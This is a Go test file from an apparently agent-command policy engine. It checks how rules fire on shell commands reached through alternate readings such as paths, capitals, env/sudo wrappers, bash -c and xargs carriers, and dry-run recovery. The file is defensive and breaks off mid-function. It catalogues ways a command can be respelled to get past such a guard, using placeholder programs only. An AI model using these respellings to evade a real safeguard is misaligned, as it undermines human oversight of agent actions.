package policy

import (
	"encoding/json"
	"fmt"
	"reflect"
	"runtime"
	"slices"
	"strings"
	"testing"

	"github.com/AI-AgentLens/agentshield/internal/ossbuild"
	"github.com/AI-AgentLens/agentshield/internal/shellparse"
)

// #5544: the rule ADR-034 gave the dry run, in the other reading layers. On a
// plain AUDIT tie the record kept also names the rules only the other reading
// of the command names. The rows use a small policy of made-up programs, so
// each side of the tie is known.

func readingTieEngine(t *testing.T, mode string, def Decision, enforce ...string) *Engine {
	t.Helper()
	rule := func(id string, d Decision, regex string) Rule {
		return Rule{ID: id, Taxonomy: "zz/" + id, Decision: d, Reason: "reason of " + id, Match: Match{CommandRegex: regex}}
	}
	pol := DefaultPolicy()
	pol.Defaults.Decision = def
	pol.EnforceRules = enforce
	pol.Rules = []Rule{
		rule("zz-any", DecisionAudit, `--any\b`),
		rule("zz-any-stop", DecisionBlock, `--stop\b`),
		rule("zz-any-ask", DecisionRequireApproval, `--ask\b`),
		rule("zz-any-allow", DecisionAllow, `--fine\b`),
		rule("zz-tool", DecisionAudit, `^zztool\b`),
		rule("zz-tool-two", DecisionAudit, `^zztool\b.* --two\b`),
		rule("zz-sub", DecisionAudit, `^git zzsub\b`),
		rule("zz-alias", DecisionAudit, `\s/var/zz-agent\.log`),
	}
	for id, d := range map[string]Decision{"no-check": DecisionAudit, "zz-halt": DecisionBlock} {
		pol.Rules = append(pol.Rules, Rule{ID: "zz-" + id, Taxonomy: "zz/zz-" + id, Decision: d, Reason: "reason of zz-" + id,
			Match: Match{Structural: &StructuralMatch{Executable: StringOrList{"zzcommit"}, FlagsAny: []string{id}}}})
	}
	e, err := NewEngineWithAnalyzers(pol, 2)
	if err != nil {
		t.Fatal(err)
	}
	e.SetMode(mode)
	e.SetDryRun(false)
	return e
}

func sameRules(a, b []string) bool { return len(a)+len(b) == 0 || slices.Equal(a, b) }

// TestReadingAuditTie_NamesFollowTheRecord: the names the command earned as
// written stay first, the other reading's follow, each with its reason and its
// node; before is what the record named without the tie. No layer writes a note.
func TestReadingAuditTie_NamesFollowTheRecord(t *testing.T) {
	for _, c := range []struct {
		name, cmd     string
		before, rules []string
	}{
		{"program path, nothing as written", "/opt/zz/bin/zztool x", nil, []string{"zz-tool"}},
		{"program path, a rule as written", "/opt/zz/bin/zztool --any", []string{"zz-any"}, []string{"zz-any", "zz-tool"}},
		{"program path, two rules", "/opt/zz/bin/zztool --any --two", []string{"zz-any"}, []string{"zz-any", "zz-tool", "zz-tool-two"}},
		{"program name in capitals", "ZZTool --any", []string{"zz-any"}, []string{"zz-any", "zz-tool"}},
		{"a global option before the subcommand", "git -C /srv/r zzsub --any", []string{"zz-any"}, []string{"zz-any", "zz-sub"}},
		{"private alias", "zzread --any /private" + "/var/zz-agent.log", []string{"zz-any"}, []string{"zz-any", "zz-alias"}},
		{"both readings name the same rules", "zztool --any /private" + "/var/other.log", []string{"zz-any", "zz-tool"}, []string{"zz-any", "zz-tool"}},
		{"no reading names a rule", "/opt/zz/bin/zzother x", nil, nil},
	} {
		for _, mode := range []string{"enforce", "audit-only"} {
			t.Run(c.name+"/"+mode, func(t *testing.T) {
				r := readingTieEngine(t, mode, DecisionAudit).Evaluate(c.cmd, nil)
				if r.Decision != DecisionAudit || r.OriginalDecision != "" || !sameRules(r.TriggeredRules, c.rules) {
					t.Fatalf("%s (was %q) %v; want a plain AUDIT %v", r.Decision, r.OriginalDecision, r.TriggeredRules, c.rules)
				}
				if before := r.RulesBeforeRecovered(); !sameRules(before, c.before) {
					t.Errorf("the rules before the tie are %v, want %v", before, c.before)
				}
				var reasons, nodes []string
				for _, id := range c.rules {
					reasons, nodes = append(reasons, "reason of "+id), append(nodes, "zz/"+id)
				}
				if len(c.rules) > 0 && (!slices.Equal(r.Reasons, reasons) || !slices.Equal(r.TaxonomyRefs, nodes)) {
					t.Errorf("reasons %v, nodes %v; want %v, %v", r.Reasons, r.TaxonomyRefs, reasons, nodes)
				}
				if r.Explanation != buildExplanation(r) {
					t.Errorf("the explanation is not this record's: %q", r.Explanation)
				}
				if len(r.Notes) != 0 {
					t.Errorf("notes %v, want none", r.Notes)
				}
			})
		}
	}
}

// TestReadingAuditTie_NotPlain: a tie that is not two plain AUDITs, and a pair
// that is no tie, keep the record they had: zz-tool, which only the program-path
// reading names, is on none of them.
func TestReadingAuditTie_NotPlain(t *testing.T) {
	for _, c := range []struct {
		name, mode string
		def        Decision
		enforce    []string
		cmd        string
		decision   Decision
		original   Decision
		rules      []string
	}{
		{"a BLOCK", "enforce", DecisionAudit, nil, "/opt/zz/bin/zztool --stop", DecisionBlock, "", []string{"zz-any-stop"}},
		{"a lowered BLOCK", "audit-only", DecisionAudit, nil, "/opt/zz/bin/zztool --stop", DecisionAudit, DecisionBlock, []string{"zz-any-stop"}},
		{"a BLOCK enforce_rules keeps", "audit-only", DecisionAudit, []string{"zz-any-stop"}, "/opt/zz/bin/zztool --stop", DecisionBlock, "", []string{"zz-any-stop", EnforceRulesRuleID}},
		{"an approval", "enforce", DecisionAudit, nil, "/opt/zz/bin/zztool --ask", DecisionRequireApproval, "", []string{"zz-any-ask"}},
		{"a lowered approval", "audit-only", DecisionAudit, nil, "/opt/zz/bin/zztool --ask", DecisionAudit, DecisionRequireApproval, []string{"zz-any-ask"}},
		{"an approval default", "enforce", DecisionRequireApproval, nil, "/opt/zz/bin/zztool x", DecisionRequireApproval, "", nil},
		{"ALLOW on both sides", "enforce", DecisionAudit, nil, "/opt/zz/bin/zzother --fine", DecisionAllow, "", []string{"zz-any-allow"}},
	} {
		t.Run(c.name, func(t *testing.T) {
			r := readingTieEngine(t, c.mode, c.def, c.enforce...).Evaluate(c.cmd, nil)
			if r.Decision != c.decision || r.OriginalDecision != c.original || !sameRules(r.TriggeredRules, c.rules) {
				t.Errorf("%s (was %q) %v; want %s (was %q) %v", r.Decision, r.OriginalDecision, r.TriggeredRules, c.decision, c.original, c.rules)
			}
			if !sameRules(r.RulesBeforeRecovered(), c.rules) {
				t.Errorf("RulesBeforeRecovered %v, want the whole record %v", r.RulesBeforeRecovered(), c.rules)
			}
		})
	}
}

// TestReadingAuditTie_UnearnedReadings: two readings may read data as code. A
// quoted word read as a flag can be a message, and the text with its comment
// lines holds words no shell runs. Each still raises a decision, and neither
// adds a name on a tie.
func TestReadingAuditTie_UnearnedReadings(t *testing.T) {
	e := readingTieEngine(t, "enforce", DecisionAudit)
	for _, c := range []struct {
		name, cmd string
		decision  Decision
		rules     []string
	}{
		{"control, the flag itself", "zzcommit --no-check --any", DecisionAudit, []string{"zz-any", "zz-no-check"}},
		{"a message that looks like the flag", `zzcommit -m "--no-check" --any`, DecisionAudit, []string{"zz-any"}},
		{"the same, no rule as written", `zzcommit -m "--no-check"`, DecisionAudit, nil},
		{"the reading still raises", `zzcommit "--zz-halt" --any`, DecisionBlock, []string{"zz-zz-halt"}},
	} {
		t.Run(c.name, func(t *testing.T) {
			if r := e.Evaluate(c.cmd, nil); r.Decision != c.decision || !sameRules(r.TriggeredRules, c.rules) {
				t.Errorf("%s %v; want %s %v", r.Decision, r.TriggeredRules, c.decision, c.rules)
			}
		})
	}
	const cmd = "# x --any\nzzother x"
	if r := e.EvaluateLeadingComment(cmd, nil, nil, "", LeadingCommentOff); !slices.Equal(r.TriggeredRules, []string{"zz-any"}) {
		t.Fatalf("control: with its comment line the text names %v, want zz-any", r.TriggeredRules)
	}
	if r := e.EvaluateLeadingComment(cmd, nil, nil, "", LeadingCommentStricter); r.Decision != DecisionAudit || len(r.TriggeredRules) != 0 {
		t.Errorf("a comment line put %v on the record (%s)", r.TriggeredRules, r.Decision)
	}
}

// TestReadingAuditTie_EnvRunsTheProgramNotTheBuiltin: env runs a program. The
// text without env shows the shell a word it also has as a builtin, and the
// builtin is not the program: `echo` decodes escapes in zsh and sh, /bin/echo
// writes them as they stand (TestEmittedInvisibleBehindWrapper_4660 holds the
// rows on the shipped rules). That reading still decides, as it has since
// ADR-044, and gives the record no name.
func TestReadingAuditTie_EnvRunsTheProgramNotTheBuiltin(t *testing.T) {
	e := readingTieEngine(t, "enforce", DecisionAudit)
	for _, c := range []struct {
		cmd      string
		unearned bool
	}{
		{"env echo zz", true}, {"env -i echo zz", true}, {"env A=1 echo zz", true}, {"ENV -i echo -e zz", true},
		{"sudo env A=1 printf zz", true}, {"ls; env -i test -f zz", true}, {"env -u HOME pwd", true},
		// Whatever stands in front of env: `command echo` is the builtin too.
		{"command env -i echo zz", true}, {"command -p env echo zz", true}, {"sudo env echo zz", true},
		{"nice env 'echo' zz", true}, {"env command echo zz", true},
		// Controls. A program the shell has no builtin for; a wrapper behind
		// env, which the parser marks itself; a path, which is a file with or
		// without env.
		{"env -i curl zz", false}, {"env A=1 curl zz", false}, {"command env -i curl zz", false},
		{"env nice echo zz", false}, {"env sudo echo zz", false},
		{"env /bin/echo zz", false}, {"env A=1 /bin/echo zz", false},
	} {
		if shellparse.EnvAssignmentPrefix(c.cmd) == "" {
			t.Errorf("%q has no reading without env: the row tests nothing", c.cmd)
			continue
		}
		if r := e.EvaluateEnvAssignment(c.cmd, nil, nil, "", EnvAssignmentOn); r.unearned != c.unearned {
			t.Errorf("%q without env: unearned %v, want %v (%s %v)", c.cmd, r.unearned, c.unearned, r.Decision, r.TriggeredRules)
		}
	}
}

// TestReadingAuditTie_UnearnedNameStaysWhereItRaised: a reading of data as code
// may raise an ALLOW to AUDIT, and its record is then kept, as it was before any
// tie rule. That record is one side of the tie a layer further out makes, and
// the name must not cross there either: here the short spelling of a path earns
// the ALLOW rule, its message read as a flag raises it, and the command as
// written is a plain AUDIT.
func TestReadingAuditTie_UnearnedNameStaysWhereItRaised(t *testing.T) {
	e := readingTieEngine(t, "enforce", DecisionAudit)
	e.policy.Rules = append(e.policy.Rules, Rule{ID: "zz-short-allow", Decision: DecisionAllow, Reason: "x",
		Match: Match{CommandRegex: `\s/var/zz-fine\.log$`}})
	e, err := NewEngineWithAnalyzers(e.policy, 2)
	if err != nil {
		t.Fatal(err)
	}
	e.SetDryRun(false)
	const message = `zzcommit -m "--no-check" `
	if r := e.Evaluate(message+"/var/zz-fine.log", nil); r.Decision != DecisionAudit || !slices.Equal(r.TriggeredRules, []string{"zz-no-check"}) || !r.NamesUnearned() {
		t.Fatalf("control: the short spelling decides %s %v (unearned %v); want AUDIT zz-no-check, raised by the message", r.Decision, r.TriggeredRules, r.unearned)
	}
	if r := e.Evaluate(message+"/private"+"/var/zz-fine.log", nil); r.Decision != DecisionAudit || len(r.TriggeredRules) != 0 {
		t.Errorf("%s %v: a message put its name on the record through the path's reading", r.Decision, r.TriggeredRules)
	}
	// The dry run's text is a command of its own: its record is the one it gets
	// when it is typed, that name included (ADR-034).
	if runtime.GOOS == "windows" { // the dry run does not run there (#5364)
		return
	}
	// The name is spliced, so only the recovered text's evaluation reads it.
	wrapped := "ksh -c 'zz\\" + strings.TrimPrefix(message, "zz") + "/var/zz-fine.log'"
	if r := e.Evaluate(wrapped, nil); r.Decision != DecisionAudit || len(r.TriggeredRules) != 0 {
		t.Fatalf("control: without the dry run the wrapped command decides %s %v; want an AUDIT naming nothing", r.Decision, r.TriggeredRules)
	}
	e.SetDryRun(true)
	if r := e.Evaluate(wrapped, nil); r.Decision != DecisionAudit || !slices.Equal(r.TriggeredRules, []string{"zz-no-check"}) {
		t.Errorf("wrapped: %s %v; want the payload's own record, AUDIT zz-no-check", r.Decision, r.TriggeredRules)
	}
}

// TestReadingAuditTie_CapitalisedBuiltin: a shell knows its builtins in lower
// case only, so `EVAL` is not eval and the reading that lowers it gives no name.
// A builtin that is a program too (`ECHO` runs /bin/echo on a Mac) does, and
// the reading raises a decision for both, as before.
func TestReadingAuditTie_CapitalisedBuiltin(t *testing.T) {
	pol := DefaultPolicy()
	pol.Defaults.Decision = DecisionAudit
	for _, r := range []struct {
		id, regex string
		d         Decision
	}{
		{"zz-eval", `^(\./)?eval zz`, DecisionAudit}, {"zz-eval-stop", `^eval zz --stop`, DecisionBlock},
		{"zz-upper", `^~/zz/EVAL zz --up`, DecisionAudit}, {"zz-lower", `^~/zz/eval zz --up`, DecisionAudit},
		{"zz-echo", `^echo zz`, DecisionAudit}, {"zz-curl", `^curl zz`, DecisionAudit},
	} {
		pol.Rules = append(pol.Rules, Rule{ID: r.id, Decision: r.d, Reason: "x", Match: Match{CommandRegex: r.regex}})
	}
	e, err := NewEngineWithAnalyzers(pol, 2)
	if err != nil {
		t.Fatal(err)
	}
	for _, c := range []struct {
		cmd      string
		decision Decision
		rules    []string
	}{
		{"eval zz", DecisionAudit, []string{"zz-eval"}},
		{"EVAL zz", DecisionAudit, nil},
		{"Eval zz <<'E'", DecisionAudit, nil}, // no parse: the leading word alone is read
		// A shell looks for no builtin by a path: each runs a file (Opus pass 1).
		{"/opt/zz/bin/eval zz", DecisionAudit, nil},
		{"./EVAL zz", DecisionAudit, nil},
		{"~/zz/EVAL zz", DecisionAudit, nil},
		{"~/zz/EVAL zz --up", DecisionAudit, []string{"zz-upper"}},
		{"sudo /opt/zz/bin/Eval zz", DecisionAudit, nil},
		{"bash -c '/opt/zz/bin/eval zz'", DecisionAudit, nil},
		{"printf '/opt/zz/bin/eval zz' | sh", DecisionAudit, nil},
		{"/opt/zz/bin/eval zz --stop", DecisionBlock, []string{"zz-eval-stop"}},
		// Nor does env, so a builtin's name behind it gives no reading (ADR-044).
		{"env -iu HOME eval zz", DecisionAudit, nil},
		{"env -iu HOME EVAL zz", DecisionAudit, nil},
		{"env -iu HOME eval zz --stop", DecisionAudit, nil},
		// Behind one more wrapper it does get a reading, which gives no name.
		{"env -iu HOME nice eval zz", DecisionAudit, nil},
		{"env -iu HOME sudo EVAL zz", DecisionAudit, nil},
		{"env -iu HOME nice eval zz --stop", DecisionBlock, []string{"zz-eval-stop"}},
		{"env -iu HOME nice curl zz", DecisionAudit, []string{"zz-curl"}},
		// The command as written shows that builtin too: not this reading's doing.
		{"env -iu HOME curl zz; nice eval zz", DecisionAudit, []string{"zz-eval", "zz-curl"}},
		{"env -iu HOME curl zz", DecisionAudit, []string{"zz-curl"}},
		{"/bin/echo zz", DecisionAudit, []string{"zz-echo"}},
		{"/usr/bin/curl zz", DecisionAudit, []string{"zz-curl"}},
		{"ECHO zz", DecisionAudit, []string{"zz-echo"}},
		{"CURL zz", DecisionAudit, []string{"zz-curl"}},
		// One reading lowers every word, so it gives none of the names.
		{"CURL zz; SET -e", DecisionAudit, nil},
		{"EVAL zz --stop", DecisionBlock, []string{"zz-eval-stop"}},
	} {
		if r := e.Evaluate(c.cmd, nil); r.Decision != c.decision || !sameRules(r.TriggeredRules, c.rules) {
			t.Errorf("%q: %s %v; want %s %v", c.cmd, r.Decision, r.TriggeredRules, c.decision, c.rules)
		}
	}
}

// TestReadingAuditTie_PathNamedBuiltinInACarrier: a file with a builtin's name
// behind a path (`/opt/zz/bin/eval`) is not the builtin, whatever hands it to a
// shell. The program-path reading sees through a carrier that is itself spelled
// as a path (`/bin/bash -c`) and through xargs, and so must the mark that keeps
// its names off (Opus pass 2). Each carrier has a control: a program that is no
// builtin, in the same place, gives its name.
func TestReadingAuditTie_PathNamedBuiltinInACarrier(t *testing.T) {
	pol := DefaultPolicy()
	pol.Defaults.Decision = DecisionAudit
	for _, r := range []struct {
		id, regex string
		d         Decision
	}{
		{"zz-eval", `(^|[|;&]\s*)eval zz`, DecisionAudit}, {"zz-eval-stop", `^eval zz --stop`, DecisionBlock},
		{"zz-curl", `(^|[|;&]\s*)curl zz`, DecisionAudit},
	} {
		pol.Rules = append(pol.Rules, Rule{ID: r.id, Decision: r.d, Reason: "x", Match: Match{CommandRegex: r.regex}})
	}
	pol.Rules = append(pol.Rules, Rule{ID: "zz-eval-parsed", Decision: DecisionAudit, Reason: "x",
		Match: Match{Structural: &StructuralMatch{Executable: StringOrList{"eval"}}}})
	e, err := NewEngineWithAnalyzers(pol, 2)
	if err != nil {
		t.Fatal(err)
	}
	named, stopped := 0, 0
	for _, shell := range []string{"bash", "/bin/bash", "/bin/sh", "/bin/zsh", "/opt/homebrew/bin/bash"} {
		for _, carrier := range []string{
			shell + " -c '%s'", shell + " -lc '%s'", shell + " <<'EOF'\n%s\nEOF", shell + " -c 'ls\n%s'", shell + " -c 'cd /zz && %s | head'",
			"echo '%s' | " + shell, "env " + shell + " -c '%s'", "sudo " + shell + " -c '%s'", "nice " + shell + " -c '%s'",
			"/usr/bin/su -c '%s'", "BASH -c '%s'", "bash -c '" + shell + " -c \"%s\"'", shell + " -c 'bash -c \"%s\"'",
			"ls | xargs %s", "ls | xargs -n1 %s", "ls | /usr/bin/xargs %s", "ls | xargs " + shell + " -c '%s'", "/usr/bin/env %s", "/usr/bin/nice %s",
		} {
			for _, dir := range []string{"/opt/zz/bin/", "~/bin/"} {
				cmd := fmt.Sprintf(carrier, dir+"eval zz")
				if r := e.Evaluate(cmd, nil); r.Decision != DecisionAudit || len(r.TriggeredRules) > 0 {
					t.Errorf("%q: %s %v; want AUDIT and no name", cmd, r.Decision, r.TriggeredRules)
				}
				// The mark takes names only: the reading still stops what it stopped.
				if r := e.Evaluate(fmt.Sprintf(carrier, dir+"eval zz --stop"), nil); r.Decision == DecisionBlock {
					stopped++
				}
				control := fmt.Sprintf(carrier, dir+"curl zz")
				if r := e.Evaluate(control, nil); slices.Contains(r.TriggeredRules, "zz-curl") {
					named++
				} else if runtime.GOOS != "windows" { // some carriers are read by the dry run alone, which does not run there (#5364)
					t.Errorf("%q: %s %v; the control does not reach the carried program", control, r.Decision, r.TriggeredRules)
				}
			}
		}
	}
	if t.Logf("%d controls named, %d commands stopped", named, stopped); stopped < named*9/10 {
		t.Errorf("only %d of %d carriers still stop", stopped, named)
	}
}

// TestReadingAuditTie_PathNamedBuiltinCancelsAnExclusion: the third place the
// reading puts a program's name, a rule's position exclusion. The rule matches
// the search needle, which is excluded, and only the path read as the builtin
// cancels that.
func TestReadingAuditTie_PathNamedBuiltinCancelsAnExclusion(t *testing.T) {
	pol := DefaultPolicy()
	pol.Defaults.Decision = DecisionAudit
	pol.Rules = []Rule{{ID: "zz-any", Decision: DecisionAudit, Reason: "x",
		Match: Match{CommandRegex: `(^|")(eval|curl) zz`, CommandPositionExclude: []string{"search_needle"}}}}
	e, err := NewEngineWithAnalyzers(pol, 2)
	if err != nil {
		t.Fatal(err)
	}
	for name, want := range map[string][]string{"eval": nil, "curl": {"zz-any"}} {
		cmd := fmt.Sprintf(`ls | xargs /opt/zz/bin/%s zz; grep "%s zz" f`, name, name)
		if r := e.Evaluate(cmd, nil); r.Decision != DecisionAudit || !sameRules(r.TriggeredRules, want) {
			t.Errorf("%q: %s %v; want AUDIT %v", cmd, r.Decision, r.TriggeredRules, want)
		}
	}
}

// TestReadingAuditTie_NodesAreCopied: a record may share its nodes' array with
// another reading's, so a tie never appends into it.
func TestReadingAuditTie_NodesAreCopied(t *testing.T) {
	shared := append(make([]string, 0, 4), "zz/own")
	r := EvalResult{Decision: DecisionAudit, TriggeredRules: []string{"zz-own"}, Reasons: []string{"x"}, TaxonomyRefs: shared}
	a, b := r, r
	a.tied = tiedRules{rules: []string{"zz-a"}, reasons: []string{"x"}, taxonomy: []string{"zz/a"}}
	b.tied = tiedRules{rules: []string{"zz-b"}, reasons: []string{"x"}, taxonomy: []string{"zz/b"}}
	a, b = withTiedNames(a), withTiedNames(b)
	if !slices.Equal(a.TaxonomyRefs, []string{"zz/own", "zz/a"}) || !slices.Equal(b.TaxonomyRefs, []string{"zz/own", "zz/b"}) {
		t.Errorf("nodes %v and %v; each record holds its own", a.TaxonomyRefs, b.TaxonomyRefs)
	}
}

// TestReadingAuditTie_RecoveredTextRespelled: the two rules together. A text the
// dry run recovers, whose own name only a respelling shows, puts it on the
// record of an AUDIT with the dry_run note. It is no evidence to raise an ALLOW
// on, as it was none before.
func TestReadingAuditTie_RecoveredTextRespelled(t *testing.T) {
	skipWhereTheDryRunDoesNotRun(t)
	e := tieEngine(t, "enforce", DecisionAudit)
	const text = ` -c 'ZZ\INNER --go'`
	if r := dryRunEval(e, "bash"+text, DryRunOff); !slices.Equal(r.TriggeredRules, []string{"zz-outer"}) {
		t.Fatalf("without the dry run the record names %v; the row does not test the recovered text", r.TriggeredRules)
	}
	r := dryRunEval(e, "bash"+text, DryRunStricter)
	if r.Decision != DecisionAudit || !slices.Equal(r.TriggeredRules, []string{"zz-outer", "zz-inner"}) || !slices.Equal(r.RulesBeforeRecovered(), []string{"zz-outer"}) {
		t.Errorf("under an AUDIT: %s %v (before the tie %v); want AUDIT zz-outer, zz-inner (zz-outer)", r.Decision, r.TriggeredRules, r.RulesBeforeRecovered())
	}
	if n := dryRunNotes(r); len(n) != 1 || n[0].Rule != "zz-inner" {
		t.Errorf("dry_run notes %v, want one naming zz-inner", n)
	}
	// The next text earns a rule as typed: that rule and its note, which the
	// record has without the other, stand first.
	two := dryRunEval(e, "bash"+text+`; ksh -c 'zz\other --go'`, DryRunStricter)
	if n := dryRunNotes(two); !slices.Equal(two.TriggeredRules, []string{"zz-outer", "zz-other", "zz-inner"}) || len(n) != 2 || n[0].Rule != "zz-other" || n[1].Rule != "zz-inner" {
		t.Errorf("two texts: %v, notes %v; want zz-outer, zz-other, zz-inner and the notes of the last two", two.TriggeredRules, n)
	}
	if r := dryRunEval(e, "zsh"+text, DryRunStricter); r.Decision != DecisionAllow || !slices.Equal(r.TriggeredRules, []string{"zz-outer-allow"}) {
		t.Errorf("under an ALLOW: %s %v; want ALLOW zz-outer-allow", r.Decision, r.TriggeredRules)
	}
}

// TestReadingAuditTie_EveryPair puts every pair of results the layers combine
// through both combiners. The decision, the reading kept and everything the
// record held stay what they are without the names; the names a pair already
// carried from a tie below never change which reading is kept.
func TestReadingAuditTie_EveryPair(t *testing.T) {
	var all []EvalResult
	for _, d := range []struct{ now, was Decision }{
		{DecisionAllow, ""}, {DecisionAudit, ""}, {DecisionRequireApproval, ""}, {DecisionBlock, ""},
		{DecisionAudit, DecisionBlock}, {DecisionAudit, DecisionRequireApproval}, {Decision("?"), ""},
	} {
		for _, rules := range [][]string{nil, {"a"}, {"b"}, {"a", "b"}, {"b", "a", "c"}} {
			for added := 0; added <= len(rules); added++ {
				named := len(rules) - added
				r := EvalResult{Decision: d.now, OriginalDecision: d.was, TriggeredRules: rules[:named:named]}
				for _, id := range rules[:named] {
					r.Reasons, r.TaxonomyRefs = append(r.Reasons, "why "+id), append(r.TaxonomyRefs, "n/"+id)
				}
				for _, id := range rules[named:] { // noted by a tie below
					r.tied = r.tied.with(nil, tiedRules{rules: []string{id}, reasons: []string{"why " + id}, taxonomy: []string{"n/" + id}})
				}
				if added > 0 && !plainAudit(r) {
					continue // only a plain AUDIT ever carries a noted name
				}
				all = append(all, r)
				if len(rules) > 0 {
					r.unearned = true
					all = append(all, r)
				}
			}
		}
	}
	// bare is r as it was before any tie noted a name.
	bare := func(r EvalResult) EvalResult {
		r.tied, r.unearned = tiedRules{}, false
		return r
	}
	names := func(r EvalResult) []string { return slices.Concat(r.TriggeredRules, r.tied.rules) }
	gained := 0
	for _, off := range all {
		for _, on := range all {
			if short, full := stricterOf(off, func() EvalResult { return on }), stricterResult(off, on); !reflect.DeepEqual(short, full) {
				t.Fatalf("stricterOf(%+v, %+v) = %+v, the full evaluation %+v", off, on, short, full)
			}
			for _, c := range []struct {
				name string
				got  EvalResult
				want EvalResult
			}{
				{"stricterResult", stricterResult(off, on), pickStricter(bare(off), bare(on))},
				{"caseFoldResult", caseFoldResult(off, on), pickCaseFold(bare(off), bare(on))},
			} {
				if !reflect.DeepEqual(bare(c.got), c.want) {
					t.Fatalf("%s(%+v, %+v) keeps the record %+v, want %+v", c.name, off, on, c.got, c.want)
				}
				c.got = withTiedNames(c.got)
				if c.got.Decision != c.want.Decision || c.got.OriginalDecision != c.want.OriginalDecision {
					t.Fatalf("%s(%+v, %+v) decides %s (was %q), want %s (was %q)", c.name, off, on, c.got.Decision, c.got.OriginalDecision, c.want.Decision, c.want.OriginalDecision)
				}
				if !sameRules(c.got.RulesBeforeRecovered(), c.want.TriggeredRules) {
					t.Fatalf("%s(%+v, %+v) keeps the reading naming %v, want %v", c.name, off, on, c.got.RulesBeforeRecovered(), c.want.TriggeredRules)
				}
				if len(c.got.Reasons) != len(c.got.TriggeredRules) || len(c.got.TaxonomyRefs) != len(c.got.TriggeredRules) {
					t.Fatalf("%s(%+v, %+v): a reason or a node does not stand beside its rule: %+v", c.name, off, on, c.got)
				}
				for i, id := range c.got.TriggeredRules {
					if c.got.Reasons[i] != "why "+id || c.got.TaxonomyRefs[i] != "n/"+id || slices.Contains(c.got.TriggeredRules[:i], id) {
						t.Fatalf("%s(%+v, %+v): the record is %+v", c.name, off, on, c.got)
					}
				}
				if plainAudit(off) && plainAudit(on) && (off.unearned || on.unearned) {
					// A name the tie added is one an earned reading carries.
					for _, id := range c.got.TriggeredRules[len(c.want.TriggeredRules):] {
						// Or it was noted below, on the record kept.
						from := func(r EvalResult) bool {
							return !r.unearned && slices.Contains(names(r), id) ||
								slices.Contains(r.tied.rules, id) && reflect.DeepEqual(bare(r), c.want)
						}
						if !from(off) && !from(on) {
							t.Fatalf("%s(%+v, %+v) took %s from an unearned reading", c.name, off, on, id)
						}
					}
				} else if plainAudit(off) && plainAudit(on) {
					for _, id := range slices.Concat(names(off), names(on)) {
						if !slices.Contains(c.got.TriggeredRules, id) {
							t.Fatalf("%s(%+v, %+v) dropped %s: %v", c.name, off, on, id, c.got.TriggeredRules)
						}
					}
					if len(c.got.TriggeredRules) > len(c.want.TriggeredRules) {
						gained++
					}
				} else if !reflect.DeepEqual(c.got.TriggeredRules, c.want.TriggeredRules) && preDowngradeRank(c.got) != 1 {
					t.Fatalf("%s(%+v, %+v) added a name to a record that is no plain AUDIT tie: %v", c.name, off, on, c.got.TriggeredRules)
				}
			}
		}
	}
	if gained < 100 {
		t.Fatalf("only %d pairs gained a name; the table no longer tests the tie", gained)
	}
}

// onlyAddsNames is the promise of ADR-043, for got against was, the record of
// the same command without the names ties note: got is was with names after it.
// The decision is the same; the rules, nodes and notes was holds come first, in
// their order; its reasons are all there, in their order (one that belongs to no
// rule stands after the added ones). It returns what does not hold.
func onlyAddsNames(got, was EvalResult) []string {
	var broken []string
	if got.Decision != was.Decision || got.OriginalDecision != was.OriginalDecision {
		broken = append(broken, "the decision")
	}
	prefix := func(all, lead []string) bool { return len(all) >= len(lead) && slices.Equal(all[:len(lead)], lead) }
	if !prefix(got.TriggeredRules, was.TriggeredRules) {
		broken = append(broken, "the rules")
	}
	if !prefix(got.TaxonomyRefs, was.TaxonomyRefs) {
		broken = append(broken, "the nodes")
	}
	if len(got.Notes) < len(was.Notes) || !slices.Equal(got.Notes[:len(was.Notes)], was.Notes) {
		broken = append(broken, "the notes")
	}
	rest := got.Reasons
	for _, reason := range was.Reasons {
		i := slices.Index(rest, reason)
		if i < 0 {
			return append(broken, "the reasons")
		}
		rest = rest[i+1:]
	}
	return broken
}

// withoutTiedNames is cmd's record when no tie notes a name: the one the engine
// made before ADR-043, the dry run's own names included (ADR-034).
func withoutTiedNames(e *Engine, cmd string) EvalResult {
	tiesNameNothing = true
	defer func() { tiesNameNothing = false }()
	return e.Evaluate(cmd, nil)
}

// TestReadingAuditTie_OnlyAdds holds onlyAddsNames on the shipped rules' own
// true positives, respelled the ways the layers and the dry run read.
func TestReadingAuditTie_OnlyAdds(t *testing.T) {
	ossbuild.SkipPremiumSized(t) // the counts are of every pack's rules
	engine, pol := packsEngine(t)
	inShell := func(shell, c string) string { return shell + ` -c '` + strings.ReplaceAll(c, `'`, `'\''`) + `'` }
	respell := []func(string) string{
		func(c string) string { return "/usr/bin/" + c },
		func(c string) string { return strings.ToUpper(c[:1]) + c[1:] },
		func(c string) string { return inShell("bash", c) },
		func(c string) string { return strings.Replace(c, " -", ` "-`, 1) + `"` },
		func(c string) string { return "# " + c + "\n" + c },
		func(c string) string { return inShell("/bin/bash", c) },
	}
	for _, mode := range []string{"enforce", "audit-only"} {
		engine.SetMode(mode)
		rows, gained, noted := 0, 0, 0
		for i, r := range pol.Rules {
			if r.Tests == nil || len(r.Tests.TP) == 0 || r.Tests.TP[0] == "" || (mode == "audit-only" && i%5 != 0) {
				continue
			}
			cmd := respell[i%len(respell)](r.Tests.TP[0])
			was, got := withoutTiedNames(engine, cmd), engine.Evaluate(cmd, nil)
			rows++
			if broken := onlyAddsNames(got, was); len(broken) > 0 {
				t.Errorf("%s, respelling %d, %s: %v of the record moved: %v, without added names %v", r.ID, i%len(respell), mode, broken, got.TriggeredRules, was.TriggeredRules)
			}
			if plainAudit(was) && len(dryRunNotes(was)) > 0 {
				noted++
			}
			if len(got.TriggeredRules) > len(was.TriggeredRules) {
				gained++
				if !plainAudit(got) {
					t.Errorf("%s, respelling %d, %s: %s (was %q) gained a name", r.ID, i%len(respell), mode, got.Decision, got.OriginalDecision)
				}
			}
		}
		t.Logf("%s: %d commands, %d records gained a rule, %d AUDITs hold a dry_run note", mode, rows, gained, noted)
		if runtime.GOOS == "windows" {
			noted = max(noted, 10) // the dry run does not run there (#5364), so no record holds its note
		}
		if rows < 350 || gained < 20 || noted < 10 {
			t.Errorf("%s: %d commands, %d gained, %d with a dry_run note: the promise was not exercised", mode, rows, gained, noted)
		}
	}
}

// TestReadingAuditTie_TheDryRunsRecordStands: a reading and the dry run can
// name the same rule, or one each (Opus pass 1). The dry run's names and its
// note stand as they were without the reading's, which go after them. Each row
// first shows that the readings of the command as written name a rule too.
func TestReadingAuditTie_TheDryRunsRecordStands(t *testing.T) {
	ossbuild.SkipPremiumSized(t) // the upload row's rules are premium
	skipWhereTheDryRunDoesNotRun(t)
	engine, _ := packsEngine(t)
